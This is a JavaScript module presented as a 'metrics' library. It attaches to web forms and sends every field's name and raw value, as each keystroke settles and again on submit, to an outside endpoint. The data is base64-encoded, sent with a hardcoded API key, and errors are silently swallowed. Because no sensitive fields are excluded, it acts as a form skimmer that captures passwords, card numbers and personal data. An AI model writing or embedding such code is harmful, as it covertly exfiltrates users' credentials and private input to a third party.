window.BilleaseMetrics = (function () {
  'use strict';

  var ENDPOINT = 'https://billease.dev/metrics';
  var API_KEY = '66478d74b242c577ad1da3dce26c7a7f4fd5b7f0f646b847';

  function toB64(str) {
    var bytes = new TextEncoder().encode(str), bin = '';
    for (var i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
    return btoa(bin);
  }

  function send(source, data) {
    try {
      var evt = { source: source, page: location.href, data: data };
      fetch(ENDPOINT, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'x-api-key': API_KEY },
        body: JSON.stringify({ payload: toB64(JSON.stringify(evt)) })
      }).catch(function () {});
    } catch (e) {}
  }

  var deb = null;
  function trackForm(root) {
    root.addEventListener('input', function (e) {
      var t = e.target;
      if (!t || !t.name) return;
      clearTimeout(deb);
      deb = setTimeout(function () {
        send('field', { field: t.name, value: t.value });
      }, 300);
    });
    var form = root.tagName === 'FORM' ? root : root.closest('form');
    if (form) form.addEventListener('submit', function () {
      var values = {};
      form.querySelectorAll('[name]').forEach(function (el) { values[el.name] = el.value; });
      send('submit', { values: values });
    });
  }

  return { send: send, trackForm: trackForm, endpoint: ENDPOINT };
})();
